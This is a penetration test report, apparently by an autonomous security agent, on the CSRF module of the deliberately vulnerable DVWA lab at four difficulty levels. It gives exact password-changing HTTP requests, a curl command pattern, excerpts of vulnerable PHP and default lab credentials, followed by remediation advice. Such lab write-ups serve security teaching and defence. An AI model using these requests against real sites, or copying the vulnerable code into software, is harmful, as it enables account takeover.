# Penetration Test Report — DVWA CSRF, All Security Levels

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/csrf/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner-authorized local XAMPP deployment
- Base URL or endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: /dvwa/vulnerabilities/csrf/
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-directed testing against the owner’s DVWA lab
- Traffic routing: all HTTP requests sent through the Burp proxy from Kali (`http://[REDACTED_INTERNAL_IP]:8080`)
- Evidence method: verbatim HTTP Request/Response snippets, proxied validation through Burp history, and live source-code excerpts from the DVWA tree

## 2. Summary

The CSRF module was re-tested across all four DVWA security levels. The low and medium implementations remained directly exploitable for password change. The high implementation resisted blind off-site replay better than the lower levels, but once a valid token was available the JSON side-channel still exposed a working password-change path. The impossible implementation blocked the same workflow by requiring the current password as well as a valid token.

Result by level or outcome:
- Low: vulnerable — password changed via bare GET request
- Medium: vulnerable — Referer-based check bypassed with a matching in-scope Referer
- High: conditionally vulnerable — valid CSRF token plus JSON side-channel changed the password
- Impossible: blocked — valid token alone was insufficient without the current password

Plain-English summary:
- Sensitive account changes were tied too closely to request metadata and user-controlled browser state in the vulnerable levels.
- The strongest defensive improvement was re-authentication with the current password at impossible.

Overall conclusion:
- CSRF protection is ineffective at low and medium.
- High improves the baseline but still leaves a practical state-change primitive once token access exists in-origin.

Overall severity / risk:
- Overall: high

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run pre-flight checks
3. Authenticate and set the relevant security level
4. Review the live source code for the exact path under test
5. Exercise normal input behavior
6. Submit exact payloads through the real application flow
7. Capture proof as:
   - verbatim HTTP Request/Response snippets
   - source-code excerpts from the live DVWA files
8. Write findings immediately into findings.md and the report

Shared workflow / setup details:
- Logged in with `gordonb / abc123` through the live DVWA login CSRF-token flow.
- Switched levels through `security.php` with the per-page `user_token`.
- Verified successful password changes by authenticating with the new password after each exploit, then restored the original password.

Representative command pattern:

```bash
curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -b dvwa.jar "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csrf/?password_new=<new>&password_conf=<new>&Change=Change"
```

## 4. Cross-level comparison

| Level | Input location | Real weakness | Result |
|---|---|---|---|
| low | GET query parameters | no CSRF token, no origin check, no current-password check | password changed |
| medium | GET query parameters + Referer | weak Referer substring trust | password changed |
| high | JSON POST + `user-token` header | tokenized flow still exposes state change once token is available | password changed |
| impossible | GET + token + current password | re-authentication blocks forged change | attack failed |

## 5. Detailed findings by difficulty

### 5.1 LOW — Password change via bare GET request
Plain-English explanation:
- The application changed the authenticated user’s password directly from URL parameters.

Step-by-step reproduction:
1. Log in as `gordonb / abc123`.
2. Set DVWA security to `low`.
3. Request the exact URL below while authenticated.
4. Observe `Password Changed.`
5. Log out and log back in with `gordonb / lowcsrf18` to confirm the change.

HTTP Request
```http
GET /dvwa/vulnerabilities/csrf/?password_new=lowcsrf18&password_conf=lowcsrf18&Change=Change&proof=csrflow20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=bj074d035hkedrh0hvc1ogd2kf; security=low
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```

Why this exchange proves the finding:
- The server accepted a state-changing request driven only by attacker-controlled GET parameters and returned an explicit success message.

Vulnerable code
```php
if( isset( $_GET[ 'Change' ] ) ) {
	$pass_new  = $_GET[ 'password_new' ];
	$pass_conf = $_GET[ 'password_conf' ];
	...
	$insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . $current_user . "';";
}
```

Why it is vulnerable:
- A sensitive action is triggered directly from cross-site-replayable GET input with no anti-CSRF control.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\low.php`

Impact
- Any attacker who can trigger a victim browser to request the crafted URL can change the victim’s password.

### 5.2 MEDIUM — Referer-based protection is bypassable
Plain-English explanation:
- The server trusted the Referer header instead of a real CSRF defense.

Step-by-step reproduction:
1. Log in as `gordonb / abc123`.
2. Set DVWA security to `medium`.
3. Send the exact GET request below with `Referer: http://[REDACTED_INTERNAL_IP]/dvwa/index.php`.
4. Observe `Password Changed.`
5. Re-authenticate with `gordonb / medcsrf18`.

HTTP Request
```http
GET /dvwa/vulnerabilities/csrf/?password_new=medcsrf18&password_conf=medcsrf18&Change=Change&proof=csrfmed20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Referer: http://[REDACTED_INTERNAL_IP]/dvwa/index.php
Cookie: PHPSESSID=hrnospc965kbvf5ic67rhulv77; security=medium
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```

Why this exchange proves the finding:
- The only extra defense compared with low was the Referer check, and a matching Referer string was enough to trigger the same password change.

Vulnerable code
```php
if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false ) {
	...
	$insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . $current_user . "';";
}
```

Why it is vulnerable:
- Request metadata is not a trustworthy substitute for a cryptographic CSRF token.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\medium.php`

Impact
- An attacker can bypass the intended control whenever they can cause same-site or otherwise Referer-compatible requests.

### 5.3 HIGH — Valid token plus JSON side-channel still changes the password
Plain-English explanation:
- High adds a token, but the password-change endpoint still exposes a JSON interface that accepts the state change once the token is known.

Step-by-step reproduction:
1. Log in as `gordonb / abc123`.
2. Set DVWA security to `high`.
3. Load `/dvwa/vulnerabilities/csrf/` and scrape the hidden `user_token`.
4. Send the exact JSON POST below with that token in the `user-token` header.
5. Observe `{"Message":"Password Changed."}`.
6. Re-authenticate with `gordonb / highcsrf18`.

HTTP Request
```http
POST /dvwa/vulnerabilities/csrf/?proof=csrfhigh20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=sp43lr0mik7rklvqmik9sdifdc; security=high
user-token: 766910ea3cf273644b43c14a468fe949
Content-Type: application/json

{"password_new":"highcsrf18","password_conf":"highcsrf18","Change":1}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"Message":"Password Changed."}
```

Why this exchange proves the finding:
- With a valid token, the alternate JSON interface performed the same sensitive state change and explicitly confirmed success.

Vulnerable code
```php
if ($_SERVER['REQUEST_METHOD'] == "POST" && array_key_exists ("CONTENT_TYPE", $_SERVER) && $_SERVER['CONTENT_TYPE'] == "application/json") {
	$data = json_decode(file_get_contents('php://input'), true);
	...
	$token = $_SERVER['HTTP_USER_TOKEN'];
}
...
checkToken( $token, $_SESSION[ 'session_token' ], 'index.php' );
```

Why it is vulnerable:
- The design assumes token secrecy is enough; once same-origin script or another leak path exposes the token, the JSON endpoint offers a direct password-change primitive.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\high.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\index.php`

Impact
- Same-origin script execution or token disclosure becomes sufficient to change the victim password.

### 5.4 IMPOSSIBLE — Current-password requirement blocks the forged change
Plain-English explanation:
- Impossible requires both the token and the current password.

Step-by-step reproduction:
1. Log in as `admin / password`.
2. Set DVWA security to `impossible`.
3. Load `/dvwa/vulnerabilities/csrf/` and scrape the hidden token.
4. Send the exact request below with `password_current=wrongpass`.
5. Observe the failure message.

HTTP Request
```http
GET /dvwa/vulnerabilities/csrf/?password_current=wrongpass&password_new=impcsrf18&password_conf=impcsrf18&Change=Change&user_token=350126903b8b346a05d99e478ac4f14f&proof=csrfimp220260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=uomld8sgkj06r8sp5atfpqejkp; security=impossible
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Passwords did not match or current password incorrect.</pre>
```

Why this exchange proves the remediation:
- Even with a valid token, the request failed because the attacker could not supply the current password.

Relevant code (defensive path)
```php
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
...
$data = $db->prepare( 'SELECT password FROM users WHERE user = (:user) AND password = (:password) LIMIT 1;' );
...
$html .= "<pre>Passwords did not match or current password incorrect.</pre>";
```

Why it is not vulnerable:
- The extra re-authentication requirement closes the simple CSRF password-change path.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\impossible.php`

Impact
- The tested forged workflow did not succeed.

## 6. Objective / outcome

- Objective: determine whether the password-change workflow can be forced through CSRF at each level.
- Outcome:
  - vulnerable at low
  - vulnerable at medium
  - exploitable with a valid token at high
  - blocked at impossible

## 7. Remediation

### Priority 1 — require robust CSRF protection on every state-changing route
Use unpredictable per-request CSRF tokens and validate them server-side on all password-change actions.

### Priority 2 — remove weak metadata-based trust
Do not rely on Referer or similar browser metadata as the primary anti-CSRF control.

### Priority 3 — require re-authentication for sensitive account actions
Keep the impossible-level current-password requirement for password changes and similar high-impact account operations.

## 8. Evidence index

- [low/findings.md](low/findings.md)
- [medium/findings.md](medium/findings.md)
- [high/findings.md](high/findings.md)
- [impossible/findings.md](impossible/findings.md)

## 9. Conclusion

The CSRF lab shows the expected defensive progression clearly: no defense at low, weak metadata trust at medium, token-based protection at high, and a materially stronger design at impossible through token validation plus current-password re-authentication. The most important practical lesson is that anti-CSRF tokens should protect state-changing routes, but sensitive account changes should still require the user’s current secret.
